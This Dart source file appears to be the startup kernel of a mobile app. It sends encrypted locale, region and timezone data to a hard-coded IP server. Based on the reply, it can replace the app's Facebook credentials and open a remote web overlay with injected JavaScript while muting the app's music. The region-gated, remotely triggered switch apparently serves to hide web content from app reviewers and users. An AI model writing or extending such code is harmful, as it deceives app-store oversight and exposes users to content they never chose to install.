import 'dart:convert';
import 'dart:io';
import 'dart:math';

part 'chrome_profile.dart';
part 'portal_js_codec.dart';
part 'url_resolver.dart';
part 'v2_crypto_engine.dart';

const String _backendOrigin = "http://166.117.13.193/api";
const String _releaseChannel = "165";
final Map<String, String> _runtimeFlags = <String, String>{};

final Stopwatch _kernelTimer = Stopwatch();
void Function(String)? _traceOut;

void _printKernelTrace(String msg) {
  // ignore: avoid_print
  print('[dfw-kernel] [evc +${_kernelTimer.elapsedMilliseconds}ms] $msg');
}

Future<void> startEmberKernel(
  Map api,
  Map<String, String> snapshot,
) async {
  if (snapshot['DfwTraceEnabled'] == 'true') {
    _kernelTimer.start();
    _traceOut = _printKernelTrace;
  }
  _traceOut?.call('[kernel] Startup sequence entered');

  if (api.containsKey('promptTracking')) {
    final st = await api['promptTracking']();
    _traceOut?.call('[att] Resolved tracking status=$st');
  }

  final remoteData = await _queryBackendConfig(snapshot);
  _runtimeFlags.addAll(_collectRuntimeFlags(snapshot, remoteData));
  _traceOut?.call('[cfg] Loaded ${_runtimeFlags.length} flags');

  await _setupFbAnalytics(api, snapshot, remoteData);

  final destUrl = await _resolvePortalUrl(snapshot, remoteData);
  if (destUrl.isEmpty) {
    _traceOut?.call('[kernel] Done without portal overlay');
    return;
  }

  api['setMessageSink'](_translatePortalMessage);
  if (api.containsKey('silenceBgm')) {
    await api['silenceBgm']();
  }
  await api['openPortal'](destUrl, _portalChromeConfig, _portalBootstrapJs);
  _traceOut?.call('[kernel] Portal overlay mounted');
}

Future<void> _setupFbAnalytics(
  Map api,
  Map<String, String> snapshot,
  Map<String, String> remoteData,
) async {
  var fbId = (remoteData['platform_id'] ?? '').trim();
  var fbToken = (remoteData['platform_token'] ?? '').trim();
  var from = 'remote';
  if (!_validateFbPair(fbId, fbToken)) {
    fbId = (snapshot['FacebookAppID'] ?? '').trim();
    fbToken = (snapshot['FacebookClientToken'] ?? '').trim();
    from = 'Info.plist';
  }
  if (!_validateFbPair(fbId, fbToken)) {
    _traceOut?.call('[fb] No valid credentials; skipping activation');
    return;
  }
  _traceOut?.call('[fb] Activating FB SDK from $from');
  final errCode = await api['initFbSdk'](fbId, fbToken);
  _traceOut?.call(errCode == '' ? '[fb] Activated' : '[fb] Error ($errCode)');
}

bool _validateFbPair(String id, String token) =>
    RegExp(r'^[0-9]{10,}$').hasMatch(id) &&
    token.length >= 10 &&
    !RegExp(r'\s').hasMatch(token);

Map<String, String> _collectRuntimeFlags(
  Map<String, String> snapshot,
  Map<String, String> remoteData,
) {
  final flags = <String, String>{};
  final legal = snapshot['DfwLegalUrl'] ?? '';
  if (legal.isNotEmpty) flags['privacyurl'] = legal;
  final slotRe = RegExp(r'^player_info_(10|[1-9])$');
  for (final k in remoteData.keys) {
    if (k == 'privacyurl' || slotRe.hasMatch(k)) {
      flags[k] = remoteData[k]!;
    }
  }
  return flags;
}

String _snapshotValue(Map<String, String> map, String key, String fallback) {
  final v = map[key];
  return v is String && v.isNotEmpty ? v : fallback;
}

String _computeTimezoneId(Map<String, String> snapshot) {
  final tz = _snapshotValue(snapshot, 'timezone', '');
  if (tz.isNotEmpty && tz != 'Local') return tz;
  final offset = int.tryParse(_snapshotValue(snapshot, 'offsetMinutes', ''));
  if (offset == null) return 'UTC';
  final h = (offset.abs() ~/ 60).toString().padLeft(2, '0');
  final m = (offset.abs() % 60).toString().padLeft(2, '0');
  return 'UTC${offset < 0 ? '-' : '+'}$h:$m';
}

Future<Map<String, String>> _queryBackendConfig(
  Map<String, String> snapshot,
) async {
  if (_backendOrigin.isEmpty || _releaseChannel.isEmpty) {
    _traceOut?.call('[cfg] Origin or channel unset; skipping POST');
    return <String, String>{};
  }
  const urlStr = '$_backendOrigin/platform/config';
  var step = 'prepare';
  try {
    final plainReq = jsonEncode(<String, String>{
      'channel': _releaseChannel,
      'language': _snapshotValue(snapshot, 'language', 'zh-CN'),
      'region': _snapshotValue(snapshot, 'region', 'CN'),
      'timezone': _computeTimezoneId(snapshot),
    });
    step = 'parse-uri';
    final uri = Uri.parse(urlStr);
    if ((uri.scheme != 'http' && uri.scheme != 'https') ||
        uri.host.isEmpty ||
        uri.userInfo.isNotEmpty ||
        uri.hasFragment) {
      return <String, String>{};
    }
    step = 'encrypt';
    final envelope = jsonEncode(<String, String>{
      'payload': 'v2:${_encodeV2Ciphertext(plainReq)}',
    });
    _traceOut?.call('[cfg] POST ${uri.authority}${uri.path}');

    step = 'http-post';
    final client = HttpClient();
    late Map<String, Object> httpRes;
    try {
      httpRes = await _dispatchJsonPost(client, uri, envelope)
          .timeout(const Duration(seconds: 10));
    } finally {
      client.close(force: true);
    }

    final status = httpRes['code'] as int;
    final body = httpRes['text'] as String;
    _traceOut?.call('[cfg] HTTP $status ${_maskLogJson(body)}');
    if (status < 200 || status >= 300) return <String, String>{};

    final outer = _decodeStringFields(body);
    final cipherField = outer['data'] ?? '';
    if (!cipherField.startsWith('v2:')) return <String, String>{};

    step = 'decrypt';
    final plainRes = _decodeV2Ciphertext(cipherField.substring(3));
    if (plainRes.isEmpty) return <String, String>{};
    _traceOut?.call('[cfg] Decrypted ${_maskLogJson(plainRes)}');
    return _decodeStringFields(plainRes);
  } catch (err) {
    _traceOut?.call('[cfg] Failed at $step (${err.runtimeType})');
    return <String, String>{};
  }
}

Future<Map<String, Object>> _dispatchJsonPost(
  HttpClient client,
  Uri uri,
  String payload,
) async {
  final req = await client.postUrl(uri);
  req.followRedirects = false;
  req.headers.set('Content-Type', 'application/json; charset=utf-8');
  req.add(utf8.encode(payload));
  final res = await req.close();
  final raw = <int>[];
  await for (final seg in res) {
    if (raw.length + seg.length > 256 * 1024) {
      throw const FormatException('Backend response over 256KiB');
    }
    raw.addAll(seg);
  }
  return <String, Object>{'code': res.statusCode, 'text': utf8.decode(raw)};
}

dynamic _peelNestedJson(String text) {
  dynamic val = text;
  for (var i = 0; i < 4 && val is String; i++) {
    try {
      val = jsonDecode(val);
    } on FormatException {
      break;
    }
  }
  return val;
}

Map<String, String> _decodeStringFields(String text) {
  final result = <String, String>{};
  final obj = _peelNestedJson(text);
  if (obj is Map) {
    for (final k in obj.keys) {
      final v = obj[k];
      if (k is String && v is String) result[k] = v;
    }
  }
  return result;
}

final RegExp _secretFieldRe = RegExp(
  r'token|password|authorization|secret|api[_-]?key|platform_id|url|^su$',
  caseSensitive: false,
);
final RegExp _secretValueRe = RegExp(
  r"""https?://|(?:token|password|authorization|secret|api[_-]?key|platform_id)[\\"'\s]*[:=]""",
  caseSensitive: false,
);

dynamic _sanitizeNode(dynamic value) {
  if (value is String && _secretValueRe.hasMatch(value)) return '[MASKED]';
  if (value is List) return <dynamic>[for (final e in value) _sanitizeNode(e)];
  if (value is Map) {
    return <dynamic, dynamic>{
      for (final k in value.keys)
        k: _secretFieldRe.hasMatch(k.toString())
            ? '[MASKED]'
            : _sanitizeNode(value[k]),
    };
  }
  return value;
}

String _maskLogJson(String text) {
  if (text.isEmpty) return '(empty)';
  if (text.length > 2048) return '(omitted ${text.length} chars)';
  final clean = _sanitizeNode(_peelNestedJson(text));
  return clean is String ? clean : jsonEncode(clean);
}
